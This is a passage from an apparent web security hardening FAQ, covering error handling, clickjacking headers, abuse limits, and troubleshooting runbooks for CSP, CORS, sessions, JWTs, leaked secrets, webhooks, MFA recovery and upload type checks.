**Short answer.** Children's products, health, financial, and legal contexts get: minimum collection enforced harder, no behavioral advertising or profiling defaults, clearer language, step-up on sensitive actions, and shorter retention. S6's line says it; the gate applies it as severity escalation.

**Why.** The harm model differs: a leaked game score is embarrassment; a leaked health or children's record is durable harm to a person who may not have chosen the risk. Regulators also treat these categories specially, which means the WARNs here escalate to BLOCK more readily (Q3's context escalation).

**What "stricter" changes in practice.**

- Collection: the justification test (Q62) applied with the presumption against collection; age gating where the category requires it.
- Sharing: vendor flows (Q65) need explicit justification; advertising tags are cut by default (Q49).
- Actions: step-up (Q26) on anything touching the category's data; export and erasure (Q64) tested as first-class flows.
- Language: plain words about what happens to the data; the privacy surface reviewed for the audience, not for the lawyers.

**Evidence.** The stricter-defaults checklist marked for the category, with the S6 lines marked accordingly.

## 10. Abuse and resilience (Q68-Q73)

### Q68. What does the UI owe the user when the API answers 401, 403, 404, 429, or 5xx?

**Short answer.** A specific message and a next step for each class -- never a raw status, never a stack trace, never a generic "something went wrong" alone. S7's first line is this table:

| Status | The user-facing message shape | The next step the UI offers |
|---|---|---|
| 401 | "Your session ended. Sign in again." | Re-authenticate, preserving unsaved input where possible |
| 403 | "You do not have access to this." | Contact path or the upgrade/account path, if real |
| 404 | "This page or item does not exist." | Back to the last known-good place |
| 429 | "Too many requests. Try again in N minutes." | The actual cooldown, then enable retry |
| 5xx | "Something failed on our side. We are on it." | Retry once, then support/report path |

**Why this is a security surface.** Enumerating resources via differing error text (Q18's oracle) starts here; a 404 that says "this invoice does not exist" versus "you cannot view this invoice" leaks existence. The neutral-message rule applies to authorization errors exactly as it does to login. And resilience UX is where attacks otherwise become outages: unhandled 429 turns one rate-limited client into a retry storm that finishes the job (Q69, Q73).

**The implementation habit.** One error-mapping layer per app (the example files in [examples/vulnerability-case-library.md](../examples/vulnerability-case-library.md) show the pattern), so the table lives in code once, and every surface inherits it.

**Evidence.** One forced error per class in a test environment, screenshot with the message and the offered action.

### Q69. How hostile can input get, and what must survive it?

**Short answer.** Assume the union of every worst case: 10k-character strings, every Unicode direction mark, emoji, control characters, null bytes, HTML that looks like the app's own markup, and padding designed to overflow exactly one layout. None of it may break layout or execute. S7's line exists because the fuzz cases are cheap to run and embarrassing to fail.

**Why.** Hostile input reaches rendering in two ways: the security way (injection, Q10) and the resilience way (layout breakage that looks like defacement to users and to security reviewers alike). RTL and emoji are not exotic -- usernames and bios contain them legitimately, so the app must handle them well, not merely refuse them.

**The working checklist per rendering surface.**

- Truncation with ellipsis and tooltips for overlong strings; length enforced server-side too (Q31).
- Bidirectional text isolated: isolate marks or CSS `unicode-bidi: isolate` so an RTL username cannot reorder the surrounding sentence.
- Emoji and rare scripts render through the same font pipeline as normal text; the test set includes them.
- Control characters and null bytes are stripped or escaped at the schema layer (Q29), never trusted to survive.
- The test payload set is one file, reused in tests and in manual QA, so "handle hostile input" is a running test, not a memory.

**Evidence.** The payload file and screenshots of the surfaces with it applied.

### Q70. What does graceful degradation look like when a third party fails?

**Short answer.** The feature's non-third-party parts keep working; the third-party part shows a bounded error with a retry; the page or app does not hang waiting on a resource that may never come. Q53's integration pass defines degradation behavior per SDK; this question is the delivery-side pattern.

**Why.** Third-party failure is routine, not exceptional: blocked networks, ad blockers, vendor outages, region restrictions. An app that hard-depends on a vendor's uptime has outsourced its own SLO (the release readiness materials in [../../collestro-ship.md](../../collestro-ship/SKILL.md) carry the availability side of this).

**The pattern.**

- Load third-party resources async, with timeouts, and never on the critical rendering path.
- Wrap the integration behind an interface in your code, so the vendor is a replaceable adapter with a stub fallback.
- Set explicit timeouts on their calls and on your patience; show the bounded error from Q68, not a spinner that outlives the session.
- Telemetry on third-party failure rates, so degradation is visible before users report it (the monitoring mapping in [references/owasp-asvs-threat-modeling.md](../references/owasp-asvs-threat-modeling.md), A09).

**Evidence.** One test with the vendor's endpoint blocked, showing the degraded flow.

### Q71. How is clickjacking prevented, and where does the defense live?

**Short answer.** Server response headers: `frame-ancestors 'none'` in CSP (or a narrowed ancestor list where embedding is intended), plus `X-Frame-Options: DENY` as the legacy belt. The UI cannot opt out of framing; the server decides.

**Why.** Clickjacking overlays your real buttons under attacker-controlled chrome; the user clicks the attacker's button and yours fires. The defense must be on the framed page's response -- a page that allows framing by default and hopes the attacker's wrapper is polite has no defense at all. S7's line and Q56's header block both carry it.

**The decision per page class.**

| Page class | Directive | Note |
|---|---|---|
| Sensitive actions (settings, payments, admin) | `frame-ancestors 'none'` | No legitimate embedder; strict |
| Normal app pages | `'none'` or a named ancestor list | Decide deliberately; default none |
| Intentionally embeddable (widgets, docs) | Named ancestors only | The allowlist is reviewed per Q48 |

**The legacy note.** X-Frame-Options predates CSP and has known quirks with multiple directives; CSP frame-ancestors is authoritative where both exist. Send both for old clients, ensure CSP wins in modern ones.

**Evidence.** Header dump of one sensitive page showing both directives, plus an embed attempt blocked in a test.

### Q72. What cleanup obligations does the S7 line mean by "timers, listeners, observers"?

**Short answer.** Everything the front end registers must be unregistered when its owner unmounts: intervals, event listeners, observers, sockets, and pending animation frames. Leaks are both a performance bug and a security surface -- callbacks holding stale data and stale references keep running with privileges their owner no longer has.

**Why.** Single-page apps live long sessions; each leaked listener is a zombie that fires into a context that has moved on, and observers on the DOM keep pages alive and observable. The S7 line is the front-end half of the hygiene that the Android skill enforces on the other platform (cancellation on lifecycle end -- the coroutines reference in [../../collestro-android.md](../../collestro-android/SKILL.md) covers the Android twin).

**The working contract.**

- Register and unregister in matched pairs (mount/unmount or setup/teardown), with the teardown written when the setup is written, not later.
- Prefer framework-managed lifecycles (component-scoped effects) over global registration; global surfaces (window, document) get explicit teardown.
- Timers are cleared, sockets are closed, and in-flight fetches are aborted (AbortController) so a stale response cannot land in a dead context.
- A cleanup audit is part of the S7 pass: search for `addEventListener`, `setInterval`, `new MutationObserver`, `new WebSocket` and match each to its teardown.

**Evidence.** The audit list with matched pairs, plus one unmount test showing zero remaining listeners.

### Q73. How do I model abuse cases so limits exist before incidents?

**Short answer.** For each feature, ask "what does this cost if one person does it a million times?" -- then cap that per user, per tenant, and per source. The limits are server-side (Q9's handoff), and the UI handles the limit responses gracefully (Q68's 429 row).

**Why.** A04 in [references/owasp-asvs-threat-modeling.md](../references/owasp-asvs-threat-modeling.md) says missing controls cannot be patched in by review; abuse limits are the classic missing control because they are invisible until the feature is popular with the wrong audience. The threat model exercise in [references/threat-model.md](../references/threat-model.md) produces the list; S7 records the outcome.

**The cost-question table, with typical caps.**

| Feature | The abuse | Typical cap shape |
|---|---|---|
| Search/export | Data mining via repeated queries | Rate limit per identity and source; result caps |
| File upload | Storage exhaustion, malware hosting | Quota per user; type and size checks (Q36) |
| Email sends | Spam relay via the app | Per-recipient and per-hour caps |
| Signup | Fake account farms | Rate limit + verification challenge, no enumeration (Q18) |
| Share links | Crawling private collections | Unguessable ids (Q25) + rate limit |

**The habit that keeps it honest.** Limits are added with the feature (S7 line marked at handover), not after the first incident; the S8 line's "server must still" slot names the ones living outside the delivered code.

**Evidence.** The limit configuration and one deliberately throttled test request.

## 11. Troubleshooting (Q74-Q98)

### Q74. We deployed a strict CSP and the app broke -- how do I untangle it?

**Symptom.** Blank screen, missing scripts, blocked XHRs, console full of "Refused to execute/load ... violates Content Security Policy directive".

**The diagnosis sequence.**

1. **Do not weaken the policy first.** Roll back to report-only (`Content-Security-Policy-Report-Only` with the same directives) if the breakage is customer-facing and urgent; the strict header comes back after the fixes below.
2. **Read the violations by directive.** Group console reports: `script-src` (inline handlers, eval, unpinned third parties), `style-src` (inline styles, style injection), `connect-src` (API hosts not allowlisted), `img-src`, `frame-src`, `font-src`.
3. **Fix scripts structurally, not by allowlisting the symptom.** Inline event handlers (`onclick="..."`) move to listeners (Q72's paired registration); `eval`, `new Function`, string `setTimeout` get rewritten (R-SEC-10); inline scripts get nonces or hashes if they must stay.
4. **Allowlist third parties deliberately.** Each vendor origin enters `script-src`/`connect-src` explicitly and passes Q47's and Q49's justification -- this is also how the policy stays auditable.
5. **Styles:** move critical inline styles into files or emit them via the allowed mechanism; style-src relaxations are tolerable (styles do not execute script in modern engines) but say so in the policy comment.
6. **Re-enable enforcement** when reports are quiet for a cycle (Q54's migration sequence); keep the report endpoint alive for regressions.

**The common causes table.**

| Cause | Signature in violations | Fix |
|---|---|---|
| Inline event handlers | `script-src` violations naming the page | Listeners with cleanup |
| eval-family code | `eval` refused | Rewrite; never add `unsafe-eval` |
| Analytics tag loader | Loader refused or loader fetching others | Pin + hash/nonce + explicit origins |
| API host missing | `connect-src` violation | Add the host explicitly |
| Inline JSON script blocks | Inline script refused | Nonce/hash the block (Q14) |

**Evidence afterwards.** The enforced header, the quiet report log, and the policy comment explaining each non-default entry.

### Q75. CORS errors on every request -- what is actually misconfigured?

**Symptom.** Browser console: "blocked by CORS policy: No 'Access-Control-Allow-Origin' header", or the preflight `OPTIONS` failing, or requests working from Postman but not the browser.

**The first reframe.** CORS errors are browser-side reading of server responses; Postman working is expected (it does not enforce CORS, Q57). The server is either not answering preflights correctly, not sending the headers, or not sending them for this origin.

**The diagnosis sequence.**

1. **Identify the failing leg.** Network panel: is the `OPTIONS` preflight failing, or does the preflight pass and the actual request fail to expose the response?
2. **Preflight failing:** check the server answers `OPTIONS` with `Access-Control-Allow-Origin` (exact origin), `Access-Control-Allow-Methods` covering the real method, and `Access-Control-Allow-Headers` covering every real header the client sends (including `Content-Type: application/json` and any custom header).
3. **Response not exposed:** for credentialed requests, the origin must be echoed exactly (not `*`), `Access-Control-Allow-Credentials: true` must be present, and the browser must be sending credentials (`credentials: 'include'` on fetch or the cookie actually being set) -- all three must line up, which is why this fails half-configured.
4. **Redirect breaks preflight:** a redirect (http-to-https, trailing-slash) on the endpoint drops CORS headers; the preflight must pass before any redirect logic (Q59's redirect discipline).
5. **Cache lying:** an intermediary caching the preflight or the response without `Vary: Origin` serves one origin's headers to another (Q60's caching discipline on the CORS headers).

**The configuration mistakes ranked by how often they appear.**

| Mistake | Signature | Fix |
|---|---|---|
| `*` with credentials | Browser rejects the response | Exact origin echo from the allowlist |
| Headers forgotten | Preflight 200 but real request blocked | Allow-Headers covers the real set |
| Origin typo / trailing slash mismatch | Header present, browser still blocks | Exact string match; normalize at config load |
| Redirect before preflight answer | OPTIONS 301/302 | Handle preflight before redirect middleware |

**Evidence afterwards.** A preflight+actual pair captured from an allowed origin, and the middleware config.

### Q76. Sessions die immediately (or never die) -- which flag or setting is wrong?

**Symptom A: endless login loop.** Login succeeds, the next request is unauthenticated. Usual causes, in order:

- The session cookie lacks `Secure` and the site mixed http into the flow, so the browser dropped it (Q21).
- `SameSite=Strict` plus an SSO or OAuth redirect: the cookie is not sent on the cross-site top-level navigation landing, so the callback looks logged out. Fix: `Lax` for the session cookie, or land first on a same-site path that then picks up the session (Q21's SameSite choice).
- Session rotation on login invalidated the new session because the id was regenerated before the store committed (Q20's same-transaction requirement).
- Clock skew between nodes expiring sessions instantly -- expiry comparisons need a shared clock and the skew tolerance (Q22).

**Symptom B: sessions that never expire.** Causes:

- Only the client cookie was deleted on logout while the server session lives (Q20: server-side invalidation).
- Sliding expiration with no absolute cap, so an active attacker never hits a wall.
- Token-based auth without server-side revocation and with long-lived access tokens -- fix with short access tokens plus rotating refresh tokens (Q23).

**The working debug pass.** Application panel: watch the cookie's flags and value across login; confirm the server store shows the session; confirm the logout endpoint invalidates server-side; then confirm rotation on privilege change.

**Evidence afterwards.** One login/logout/rotate cycle recorded with cookie dumps per step.

### Q77. The browser logs mixed-content warnings -- what is still insecure and how do I fix it?

**Symptom.** Console: "Mixed Content: The page at https was loaded over HTTPS, but requested an insecure resource". Some assets load, others are blocked outright.

**What is actually happening.** Modern browsers block *active* mixed content (scripts, iframes, XHR over http) automatically; *passive* content (images, audio, video) still loads -- which means your page's https trust is quietly polluted: the http image can be swapped on the wire, and the request leaks page context in the Referer. Passive does not mean harmless.

**The fix sequence.**

1. **Inventory from the console plus the page source.** The console names each asset; also grep templates and CMS content for `src="http://` and `url(http://`.
2. **Fix at the source, not with a protocol-relative hack.** Change the asset URL to https, or move the asset into your own origin/CDN (Q49's self-hosting habit). Protocol-relative (`//cdn.example`) resolves to https on https pages but reintroduces http on any http surface -- it is a transitional artifact, not a fix.
3. **Database-hosted content needs a data fix, not a template fix.** Old CMS rows carry absolute http URLs; migrate them once, or rewrite on render at the sanitizer layer (Q16's render-time pass is the natural place).
4. **Add the belt-and-suspenders header.** `Content-Security-Policy: upgrade-insecure-requests` upgrades requests automatically; it is a good intermediate but not a substitute for fixed URLs -- the policy goes away someday and the rot returns.
5. **Verify with a clean profile.** Hard-reload with the cache disabled; cached http responses mask the fixes during testing.

**The trap.** Third-party embeds that hand you an http snippet (old vendor docs): upgrade to the vendor's current embed, pin it (Q47), and if the vendor has no https embed, that vendor fails Q49's justification.

**Evidence afterwards.** A clean console on the worst page and the CSP header (if the upgrade directive is kept) documented.

### Q78. Header scanners say we fail, but our config looks right -- where are the headers going?

**Symptom.** The app config sets all the security headers; an external scanner (or a stakeholder's check) reports them missing; yet some environments show them fine.

**The usual suspects, in order.**

1. **The edge is stripping or overwriting.** CDN/proxy layers often have their own header config that replaces the app's; the origin's headers lose. Verify with `curl -sI https://app.example.com` against the public host -- not against the origin directly -- and compare with `curl -sI` to the internal service.
2. **Different config per environment.** The staging proxy sets headers, production's edge config does not (or vice versa); scanner hits the environment nobody checked. Test every public hostname, including apex vs www and any regional host.
3. **Headers set only on certain responses.** Framework middleware that adds headers to HTML responses but not to JSON, or to 200s but not to errors -- scanners probing a 404 report failure. The rule (R-SEC-45) is the full baseline on *every* response.
4. **The scanner probes a path your app redirects.** A redirect to a login page can shed headers added after the redirect; check the chain with `curl -sIL`.
5. **Duplicate header confusion.** Two layers both emitting the same header produce duplicates; some scanners treat that as a fail and some browsers take the first only. Remove one source.

**The working verification.** One script that curls every public hostname and asserts the baseline headers from Q56; run it in CI against staging, and on release against production. The scanner disagreement then has a one-command answer.

**Evidence afterwards.** The header dump per public hostname, matching the baseline.

### Q79. JWTs "work" but sessions behave oddly -- what are the pitfalls beyond validation?

**Symptom.** Users cannot log out "fully"; revoked users still pass checks; refresh storms after idle; tokens in URLs showing up in logs.

**The pitfall catalog, with the fix for each.**

- **No revocation path.** A JWT is valid until exp by construction; "logout" that only drops the client copy does nothing. Fix: short-lived access tokens (minutes) plus a server-side denylist or a session version claim checked per request for anything that must revoke immediately (Q23's shape).
- **Long-lived access tokens.** A 30-day token converts every leak into a month of access. Fix: minutes-scale access tokens, rotating refresh tokens with reuse detection (a replayed old refresh token kills the family -- that is the alarm).
- **Refresh races.** Multiple tabs refreshing concurrently invalidate each other's tokens or mint parallel sessions. Fix: single-flight the refresh (one request per session at a time; others await the result), and make rotation atomic server-side.
- **Tokens in URLs.** A JWT as a query parameter lands in access logs, browser history, and Referer headers (Q42's URL rule). Fix: headers or cookies only.
- **Clock skew and exp semantics.** Strict `exp` comparison across a cluster with drifting clocks logs users out randomly; a tolerance plus NTP discipline fixes it (Q22).
- **Storing the full token when only claims are needed.** Client-side code that decodes and trusts claims (role, tenant) without server enforcement is law 12's violation wearing a JWT costume; the server re-checks authorization per request regardless of what the token says.

**The debug pass.** Decode the token (never on an untrusted surface), confirm iss/aud/exp/alg (Q22), inspect the refresh path in the network panel for the race, and check the logs for tokens-in-URL occurrences (Q42).

**Evidence afterwards.** The token lifetime table (access, refresh, revocation mechanism) and one revocation test: revoke, then watch the next request fail.

### Q80. A dependency scanner fires a critical in CI -- what is the runbook?

**Symptom.** The audit/scan step fails the build: a critical advisory in a (transitive) dependency. The merge queue is blocked and the author has never seen the advisory before.

**The runbook.**

1. **Read the advisory, not the score.** Identify the vulnerable function or configuration, the patched version, and any documented workarounds (Q50's triage questions start here).
2. **Locate the dependency in *your* tree.** `npm ls <pkg>` / the lockfile / the dependency-graph view: direct or transitive, and who pulls it in.
3. **Reachability in one pass.** Does our code (or the direct dependency that wraps it) call the vulnerable path with untrusted input? If clearly unreachable, record that in the triage note with the reasoning -- unreachable does not mean ignorable, it means scheduled (Q50's table).
4. **Pick the fix, in order:** upgrade to the patched version (semver-compatible bump first); if the transitive path pins it low, force the resolution at the tree root (overrides/resolutions) with a comment; if no patch exists, evaluate the workaround (config change, removing a feature flag, WAF rule) and the replacement option (Q51's ladder).
5. **Land it with evidence.** The PR carries the advisory link, the reachability note, and the re-run scan output. The S8 line mentions the remediation if it touched the delivery.
6. **Watch for the follow-on.** Fixes occasionally break APIs -- the contract tests around the dependency's surface (the testing guidance in [../../collestro-build.md](../../collestro-build/SKILL.md)) are what make step 4 cheap.

**The hygiene that prevents the next one.** Scans on schedule and in CI (R-SEC-41), the SLA in writing, and the alert-to-triage mapping automated so step 1 happens within the SLA window, not when someone notices.

**Evidence afterwards.** The triage record: advisory, reachability decision, fix, re-scan output.

### Q81. The scanner keeps crying wolf -- how do I handle false positives without muting real findings?

**Symptom.** SAST, secret scanners, and dependency tools report findings that are not real: test fixtures flagged as secrets, a "SQL injection" in a parameterized builder, framework-internal patterns. The team's instinct is to suppress the tool; the correct instinct is to suppress the *finding, with justification*.

**The working process per finding.**

1. **Verify by hand first.** Read the flagged line and the data flow. A false positive confirmed by a human is worth ten auto-suppressions, because the habit of reading is what keeps the tool honest.
2. **Suppress at the narrowest scope, with a reason.** Inline suppression on the line or the file, with the justification in the suppression comment (`// false positive: value is a constant, see R-SEC-10`) and an expiry or review date where the tool supports it. Never suppress whole rules or whole projects.
3. **Fix the cause of the noise, not the symptom.** Secret scanners firing on test fixtures: move fixtures to explicitly-allowlisted dummy values (`FAKE_KEY_FOR_TESTS`) or teach the scanner the fixtures path -- the scanner config is a maintained artifact (the tooling notes in [sources/security-tooling-repos.md](../sources/security-tooling-repos.md)).
4. **Track the ratio.** A rule with a high confirmed-false-positive rate gets tuned once, on the record; a rule that keeps producing real findings gets louder, not quieter.
5. **Re-review suppressions on a schedule.** Suppressions are claims about code; code changes, so the list is re-read quarterly (the same discipline as Q39's rotation).

**The line that keeps this safe.** Suppression is a *documented decision by a person who read the code*; an unreviewed bulk suppression is the misrepresentation named in Q4 -- it creates the exact "silent gap" the gate forbids.

**Evidence afterwards.** The suppression list with reasons and dates, and the tooling config showing the tuning.

### Q82. A secret was committed -- what is the full response, and do I rewrite git history?

**Symptom.** A secret scanner (or a colleague) finds an API key, token, or password in a commit -- possibly an old one, possibly already pushed.

**The response order, and why it starts outside git.**

1. **Revoke and rotate first (Q39's procedure).** Git history is *forever*: forks, clones, CI caches, and mirrors already have it. The key is burned the moment it was committed; the fix is at the provider, not in the repo. Never treat history rewrite as the primary control.
2. **Search for use while exposed.** Provider-side audit logs for the old value's activity window; unexplained calls are incident scope now.
3. **Assess the blast radius.** What did the key grant? What else shares the secret or the pattern (same key in another service, same password reused)? Rotate siblings.
4. **Remove the secret from current code** so the scanner goes green and the replacement (runtime injection, Q37) lands.
5. **History rewrite -- decide honestly.** For a private repo with a small trusted set: rewriting (filter tooling) removes casual exposure from clones going forward, at the cost of a coordinated force-push; announce it, get consent, re-clone. For anything with forks, CI mirrors, or public exposure: assume history is retained forever and say so -- the rotation in step 1 is the actual control. Do not let "we rewrote history" stand in for "we rotated".
6. **Close the loop.** The scanner should have caught this pre-push (the hook setup in [sources/security-tooling-repos.md](../sources/security-tooling-repos.md)); add the missing pre-commit/pre-push scanning and the CI gate so the class of event stops recurring. The incident notes record the window, the search, and the prevention step.

**The common mistake.** Deleting the commit and moving on: the deletion is visible in history, the key stays valid, and the scanner still finds it in the old ref. Rotation is the control; everything else is hygiene.

**Evidence afterwards.** The incident note: exposure window, rotation timestamps, audit-log findings, prevention change.

### Q83. Our validation is so strict that real users cannot sign up -- how do we relax it without weakening security?

**Symptom.** Support tickets: a name with an apostrophe or a hyphen rejected; a plus-addressed email refused; a European postcode or a Japanese address rejected by a US-shaped regex; a password manager's generated password refused by composition rules; autofill filling nothing.

**The diagnosis.** Almost always the validation is a blocklist-era regex written as if inputs were a closed set. The fix is not "remove validation" -- it is moving from assumptions about *content* to checks about *safety*.

**The replacement rules, per field class.**

- **Names and free text:** stop rejecting characters; validate length (Q31), strip control characters, Unicode-normalize (Q30), and store what the user typed. Apostrophes, hyphens, spaces, diacritics, CJK, and emoji are all legitimate; the injection risk lives in the *output* encoding (Q10), not in the stored string, so output escaping already covers O'Brien.
- **Emails:** validate structurally (one `@`, non-empty local and domain parts, a resolvable MX where the flow requires delivery) and treat delivery -- not pattern matching -- as the real verification (a confirmation email). Accept plus-addressing and mixed case; normalize for comparison only (Q30). Rejecting `user+tag@example.com` fights password managers and alias services for zero security gain.
- **Phones and addresses:** use a maintained library (E.164 parsing, address validation services) instead of hand-written country regexes; allow free-form "address line 2" fields rather than forcing the form's boxes.
- **Postcodes and IDs:** country-aware validation where the country is known, plus an escape hatch ("my code is not accepted") routed to support -- never a silent block.
- **Passwords:** length floor and breach screening (Q32), no composition rules, no paste blocking, generous length ceiling.
- **Numbers and dates:** keep strict -- these are the fields where strictness is correctness (Q29), and the strictness here rarely blocks real users.

**The security that must NOT be relaxed.** Length caps, unknown-field policy, format checks on machine-facing fields (ids, tokens, redirect targets), server-side re-validation (Q28), and authorization. Relaxation applies to *human-shaped* content; it never applies to *machine-shaped* contracts.

**The process fix.** When a user is blocked, the error says exactly what is wrong and what to do (Q68's "next step" column), and there is a support path with a response SLA. A silent block with a red border is both a UX failure and a data-quality blind spot -- you never learn which regex is wrong.

**Evidence afterwards.** The field-by-field validation table (content rules vs safety rules) and the support tickets that triggered the change, closed.

### Q84. The webhook signature verifies in local tests but fails in production -- what differs?

**Symptom.** The vendor's signature check passes against a saved payload and fails on live deliveries; or it fails only through one environment (works through the tunnel, fails behind the load balancer).

**The cause catalog, ranked.**

1. **The body was re-serialized before verification.** The framework parsed JSON and the handler signed `JSON.stringify(parsed)` -- key order and whitespace differ from the raw bytes, so the HMAC differs (Q52's step 1: sign the *raw body*). The test passed because it fed the saved raw string; production parsed first. Fix: capture the raw body before the parser (a pre-parser hook or `verify` callback that stores the raw buffer), verify, then parse.
2. **A proxy or body-reading middleware consumed the stream.** Two readers of the request body: the signature middleware and the parser both read it; the second gets an empty or consumed stream. Fix: read once, cache the buffer, share it.
3. **Charset and encoding mangling.** The body arrived as latin-1-decoded text and was re-encoded as UTF-8 before hashing. Fix: hash bytes, never decoded-and-re-encoded strings.
4. **The proxy transformed the request.** A WAF or CDN that rewrites the body (injecting beacons, normalizing whitespace) breaks byte-exact signatures; exclude the route from transformation or verify through the vendor's timestamp-tolerant scheme.
5. **Wrong secret or wrong key id.** Key rotation changed the vendor's signing secret; the code resolves an old id from the store (Q52's step 4). Check which secret version the header names.
6. **The signature scheme differs per vendor version.** Some vendors moved from plain HMAC to `t=timestamp,v1=...` headers; the parser expecting the old shape fails on new headers. Read the current scheme, not the remembered one.

**The debugging sequence.** Log (at debug level, and scrub per Q42) the raw body's length and first bytes plus the received signature; recompute locally over those exact bytes; the mismatch location tells you which cause applies. Byte length differing from the vendor's expectation points to proxy transformation; same bytes, different HMAC points to encoding or secret.

**Evidence afterwards.** One captured failing delivery walked through the fix, and the handler code showing raw-body capture before parsing.

### Q85. Reset and OTP emails land in spam (or vanish) -- how is that a security review item?

**Symptom.** Users report missing reset or OTP emails; support resets accounts manually with an ad-hoc identity check.

**Why the gate cares.** A reset flow whose email does not arrive pushes the organization toward manual overrides -- and an unverified manual override is a full auth bypass with worse logging than the endpoint ever had. Deliverability is a security property of the recovery path (Q27's checklist assumed the email arrives).

**The diagnosis and fix list.**

- **Sending infrastructure:** transactional mail goes through the provider's API with an authenticated sending domain (SPF, DKIM, DMARC in place and aligned). A shared corporate SMTP relay or an unauthenticated server fails all three and the spam folder absorbs the result.
- **Content triggers:** subject lines that look like phishing ("URGENT: your account"), link-only bodies, shortener URLs, and image-heavy templates raise spam scores; transactional templates should be plain, specific, and consistent with the sender identity users already trust (Q33's sender consistency).
- **Volume reputation:** the same infrastructure sending marketing blasts poisons transactional deliverability; separate sending identities and IPs.
- **Bounces and suppression lists:** the provider suppresses a failed address forever unless the code clears it; a "vanished" email is often a suppressed one. Log delivery events (not contents, Q42) so support sees "sent, bounced, suppressed" instead of guessing.
- **The code path:** token generation and expiry happen server-side before the send is attempted; a send failure must not consume the token silently -- the user retries, the flow stays coherent (Q27's single-use discipline).

**The support-path guardrail.** Manual overrides require the verification procedure (Q64's erasure-path identity rule applies: verification must not become a bypass), a second approver for high-value accounts, and a log entry per override. Review override volume monthly -- a rising trend means the automated path is broken, and the bypass is becoming the norm.

**Evidence afterwards.** The sending-domain auth records, one delivered message header showing SPF/DKIM/DMARC passing, and the override log review.

### Q86. The rate limiter blocks the whole office (or one power user) -- how do we fix throttling that punishes real users?

**Symptom.** A company's staff behind one NAT share an IP and trip the per-IP limit; a data-heavy legitimate user hits per-account caps doing their job; mobile users behind carrier NATs fail intermittently.

**The diagnosis.** The limiter keys on one dimension (IP) with one threshold for all endpoints. Q19's contract asked for per-identity, per-source, and progressive limits -- this is what happens when only the third got built.

**The fix pattern.**

- **Key by identity for authenticated surfaces.** Logged-in requests throttle per account; IP-based limits stay as a second, higher ceiling for volume attacks -- the office shares an IP but not an account, so identity keying unblocks them while the volumetric ceiling still catches floods.
- **Raise ceilings where the cost is low.** A read-heavy search endpoint can afford more requests per minute than a password reset; per-endpoint budgets (Q73's cost-question table) replace one global number.
- **Progressive response, not hard blocks.** Throttled users see the 429 with a cooldown (Q68's row), not a block page; automated clients see `Retry-After`. A CAPTCHA or proof-of-work step for unauthenticated abuse is gentler than refusing service to the shared egress.
- **Allowlist shared egress deliberately.** Known office IPs and carrier ranges can get a raised per-IP ceiling -- with the allowlist reviewed on the rotation schedule (Q39), because an allowlisted IP is an attack gift if it lapses.
- **Watch false negatives too.** After the fix, confirm the limiter still fires on the abuse patterns it existed for: the probe run from the gate evidence pack (Q19) re-run monthly.

**The trap to avoid.** Exempting "trusted" user agents or referrers from limits -- both are attacker-controlled strings, and the exemption becomes the bypass.

**Evidence afterwards.** The limiter config with its keying table and one office-egress test that passes while the abuse probe still throttles.

### Q87. A user locked out of MFA needs recovery -- how do we do it without building a bypass?

**Symptom.** Lost phone, broken authenticator, expired backup codes; the user cannot log in; support wants to "just disable MFA".

**The principle.** Recovery is authentication with different evidence, not an exception to authentication. Every recovery path is a door attackers will use if it is weaker than the front door (law 5, complete mediation, in [laws/security-laws.md](../laws/security-laws.md) -- every request to a privilege-relevant operation passes the same kind of check).

**The recovery design that holds.**

- **Pre-enrolled backup codes** are the primary path: generated at MFA setup, single-use, stored hashed (they are password-equivalents, Q40's discipline), shown once with an explicit "these are your recovery codes" moment. Users who have them recover without support.
- **Support-assisted recovery** requires evidence proportional to the account's value: identity verification through a channel the attacker does not control, a waiting period during which the legitimate owner can veto (an email to the registered address announcing the pending MFA reset), and step-up on the next login (Q26).
- **The recovery event is loud:** all sessions invalidated on recovery completion (Q20), the security-event email goes out, and the action is logged with the approver -- the same trail as Q85's overrides.
- **High-value accounts** (admins, finance) get a second approver and, where the organization supports it, an offline identity check -- the step-up severity follows Q67's stricter-context logic.
- **What never exists:** a magic support URL that drops MFA with no verification, a recovery question whose answer is public-record data, or "we will text you a code" to the number the requester supplies.

**The test.** Red-team the recovery path annually: attempt recovery as an attacker with public information only. Every finding is a BLOCK, because this path equals the password in power.

**Evidence afterwards.** The recovery runbook, one rehearsed recovery, and the red-team finding list (hopefully empty).

### Q88. The upload check rejects a valid file (or accepts a disguised one) -- what is wrong with our type checking?

**Symptom.** Valid HEIC/AVIF files rejected; a `.jpg` that is really an SVG accepted; office documents with macros sail through; the "type" check trusted the filename.

**The diagnosis.** The check trusted client-declared metadata: the filename extension or the multipart Content-Type -- both attacker-controlled and both frequently wrong even from honest clients (OS differences, camera formats).

**The correct verification stack (Q36's server-side half, in order).**

1. **Magic bytes:** read the file's leading bytes and identify the true format with a maintained detection library; map it to the canonical type. Note the edge: some formats are containers (TIFF, ZIP-based formats like docx) -- decide which members you allow.
2. **Allowlist by real need:** the product says which types it accepts; the allowlist is the server-side contract (Q29's enum discipline). "We accept images" means jpeg, png, webp, avif as detected -- not "anything with an image extension".
3. **Re-encode where possible.** Images decoded and re-encoded through a vetted library arrive clean (payloads for image-processing bugs die in the decode step); the output becomes the stored object, not the upload.
4. **Active content policy:** SVG is markup (Q15) -- either refuse it, re-render it to raster, or store it with the serving discipline of Q58; office formats carry macros, so macro-capable formats are typically refused outright for display purposes.
5. **Polyglot resistance:** the detection plus re-encode pair kills most polyglots; for the residual classes, serve with `nosniff` and `Content-Disposition: attachment` (Q58) so even a mislabeled object stays inert.
6. **Size and count before buffering** (Q31), as always -- the type check is not a substitute for the resource checks.

**The UX guardrail.** Reject with the honest reason ("this file is a PDF named .jpg") and the accepted list; a generic "invalid file" sends users into a rename-retry loop that produces worse uploads.

**Evidence afterwards.** The detection library call site, the allowlist, and one polyglot test file refused.

### Q89. The CSP report endpoint is drowning in violations -- which are attacks, which are regressions?

**Symptom.** The report collector receives thousands of entries per day: blocked inline scripts, refused third-party calls, odd data: URIs. The team cannot tell bugs from probing.

**The triage structure.**

- **Group by directive and source, not by raw volume.** A thousand identical `script-src` violations from one stale cached page are one regression; three distinct violations from a new user agent segment are worth reading. The collector groups by (directive, blocked-URI pattern, source page) and counts.
- **Regression class:** violations from your own origins and known third parties after a deploy -- a change shipped something the policy does not know. Fix the policy or the code (Q54's sequence); these are the majority in healthy deployments.
